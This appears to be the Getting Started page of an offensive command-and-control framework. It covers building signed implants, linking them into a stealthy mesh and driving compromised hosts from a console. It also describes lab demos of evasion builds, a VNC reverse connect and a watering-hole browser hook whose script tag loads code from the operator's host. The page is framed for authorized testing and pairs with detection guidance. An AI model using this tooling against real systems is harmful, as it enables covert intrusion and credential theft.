# Getting Started

This walkthrough takes you from a clean checkout to a working two-node mesh with an operator console. There is no team server to stand up.

> **Authorized use only.** Run Raccoon's Den only against systems you are authorized to test, inside an engagement scope. See [OpSec and Honesty Contract](OpSec-and-Honesty-Contract.md).

## 1. Build

```bash
make init        # install OS prerequisites (Go, Python venv, Docker, operator key)
make kitgen
make controller
```

`make init` prepares the host for the OS you are on and writes an operator
keypair + mesh PSK to the gitignored `bin/operator-key.env` if none exists.
`kitgen` and `controller` are produced in `bin/`. See
[Installation and Build](Installation-and-Build.md) for garble/obfuscated builds
and cross-compilation.

## 2. Create an operator key

The source ships with no default signing key and runs fail-closed. Generate a keypair:

```bash
kitgen keygen
# → prints an Ed25519 public key (bake into rascals) and a private key (keep secret)
```

Bake the **public** key into implants; keep the **private** key for signing in (`$APP_SYNC_KEY` / `sign`). Never put the private key on argv or in the repo.

## 3. Generate a rascal

```bash
export RD_OPERATOR_PUBKEY=<public-key-from-keygen>
kitgen generate --os linux --arch amd64 --key "$RD_OPERATOR_PUBKEY" --out rascal
```

The default is a **stageless** implant. For smaller initial-access footprints or fileless delivery, see [Deployment Modes](Deployment-Modes.md).

## 4. Start the mesh

Choose a shared mesh PSK and export it. Do not pass it on argv: `-psk` defaults to `$MESH_PSK`, so exporting the variable and omitting the flag keeps the secret out of the process list and command-line audit logs.

```bash
export MESH_PSK='choose-a-strong-shared-key'
./rascal -discovery both          # reads $MESH_PSK from the environment
```

Start a second rascal on the target and point it at the first via `-bootstrap` (or a [dead-drop](Discovery-and-Bootstrap.md) so no fixed address is baked in):

```bash
./rascal -discovery both -bootstrap /ip4/<node1-ip>/tcp/<port>/p2p/<peerID>
```

## 5. Drive it from the controller

In the same shell as your local rascal:

```bash
export APP_SYNC_KEY=<your-operator-private-key>
./controller            # add -graph for the web console
```

REPL basics:

```
peers                   # see who's in the mesh
use <peerID>            # select a target
info                    # host/OS/user/pid/cwd
ps                      # processes (AV/EDR highlighted)
ls /                    # browse
back                    # deselect
```

Sign in with `sign -path <keyfile>` if `$APP_SYNC_KEY` is unset. Commands to peers are Ed25519-signed and verified fail-closed.

## 6. Operating guidance

Before using this against real systems, read [Recommendations & Deployment Playbook](Recommendations.md). Key points:

- Generate the operator key and a per-engagement PSK first; both steps are mandatory (no default key, fail-closed signing).
- Prefer a dead-drop bootstrap over a baked multiaddr so rotating infrastructure does not require rebuilding implants.
- Match mode to access: stageless when you control the foothold, staged for a size-constrained dropper. The Mode-3 shellcode stub is a documented rest-gap and is not buildable.
- Enable stealth deliberately rather than maximally; see the posture-based combinations in the playbook.

## Demo environment

Two scripts, run in order:

```bash
./scripts/full-live-demo.sh start        # three operators, two meshes, three segments
./scripts/browser-hook-demo.sh           # browser-hook scenario on top of it
```

The full-live demo brings up three operator consoles across two isolated meshes, a third network segment, and the newer scenarios in one run:

| Stage | Contents | Disable with |
|---|---|---|
| Multi-operator | **carol** joins mesh A as a co-operator (same PSK, own key, own console port). Consoles share `pkg/opchat` sealed chat and presence; all checks are cross-console, and **bob on mesh B receives nothing**. 7 checks | always on |
| SMB segment | Third network `fld-seg-smb` pinned to `10.77.42.0/24` with a Samba fileserver reachable only through one dual-homed pivot rascal. Covers SMB Browser peer mode and `route probe`. 6 checks | `SMB=0` |
| In-memory BOFs | 64 BusyBOF tools, a BOF-to-BOF pipe chain, and the VNC server BOF's reverse connect on the cgo rascal; asserts output. 10 checks | `BOFS=0` |
| Evasion Profile Builder | Posts `/api/evasion/build`, follows the SSE stream, downloads and runs the artifact: a rascal that joins the mesh and answers signed commands. Requires kitgen in the image (~100 MB). 9 checks | `KITGEN=0` |
| Threat-intel feeds | Seeds the corpus in `fld-a-op` and refreshes once (~28 outbound HTTPS requests). The console opens with real alerts. | `INTEL=0` |
| Browser hooks / watering hole | Invokes `scripts/browser-hook-demo.sh`: compromised news site, support desk, a real Chromium, 16 checks | `HOOKS=0` |

Layout:

```
fld-mesh-a   172.23.0.0/16   alice + carol (co-operators, sealed chat + presence)
fld-mesh-b   172.24.0.0/16   bob           (different PSK → different pnet → invisible to A)
fld-seg-smb  10.77.42.0/24   the fileserver, behind one dual-homed pivot
```

The intel refresh is the only stage that talks to the internet. `stop` also removes the hook victim container.

### Browser-hook / watering-hole demo

`browser-hook-demo.sh` requires the full-live demo because the hook listener runs inside the console process. In one container it stands up a deliberately vulnerable **support desk** (`/queue`, `/agents`, `/settings`, `/admin/vault` behind an HttpOnly cookie) and a second site, the **watering hole** (`/news`), which the desk's agents read. A headless Chromium signs in, then reads the news site, and the following run once each: the targeting gate (scanner-shaped visitors get 0 bytes, the target gets the payload), `capture`, `netprobe`, `swgen`, an overlay credential typed through CDP, and a `mirror` of the session-gated vault.

Simulation caveats:

- The compromise is a `POST /implant` that places the script tag on the news site; a real watering hole needs an actual weakness in that third-party site, which nothing here finds.
- Both sites are served by one process on one port, making the watering hole same-origin with the application so `mirror` succeeds. On a real third-party domain the Same-Origin Policy refuses that task.
- The victim browser runs with `--disable-background-timer-throttling`; a real victim's background tab is throttled, so a real beacon slows rather than stops.

Published lab sites:

| URL | Contents |
|---|---|
| `http://127.0.0.1:8080/news` | The compromised industry-news article hosting the implanted `<script src="http://fld-a-op:8099/….js">`. |
| `http://127.0.0.1:8080/queue` | The target support desk. `/agents` and `/settings` return **403** until a credential arrives (the overlay module's job). |

`SITE_BRIDGE` changes the port; `SITE_BRIDGE=0` keeps the sites container-internal. Both ports are loopback-only: `hookvictim` is vulnerable by design. The scenario asserts both pages from the host and checks bodies rather than status codes.

The hooked browser's DevTools endpoint is published on `127.0.0.1:9333` (a socat hop, since Chromium binds its debug port to container loopback). Point Chrome at `chrome://inspect` → *Configure* → `127.0.0.1:9333`. Loopback-only: that endpoint is full control of the browser.

`CDP_BRIDGE` and `SITE_BRIDGE` are starting points; `full-live-demo.sh` bumps each to the next free port and prints the port it used.

`./scripts/browser-hook-demo.sh stop` removes the victim container; the listener keeps running until `hook stop`.

## Next steps

- [Command Reference](Command-Reference.md) — operator/peer command surface.
- [Rascal Agent](Rascal-Agent.md) — every implant flag (transport, discovery, stealth, LoTS).
- [Architecture](Architecture.md) — how the serverless mesh works.
- [Deployment Modes](Deployment-Modes.md) — stageless vs staged vs shellcode.
- [Stealth Modules](Stealth-Modules.md) — gatekeeper, wire obfuscation, dead-drops, self-destruct.
- [Web UI](Web-UI.md) — graph console, file browser, evasion builder.
- [Detection Engineering](Detection-Engineering.md) — paired blue-team guidance.

There is also a local Docker demo (`demos/live-mesh/docker-live-demo.sh`) that stands up an operator + peer mesh with the graph UI.
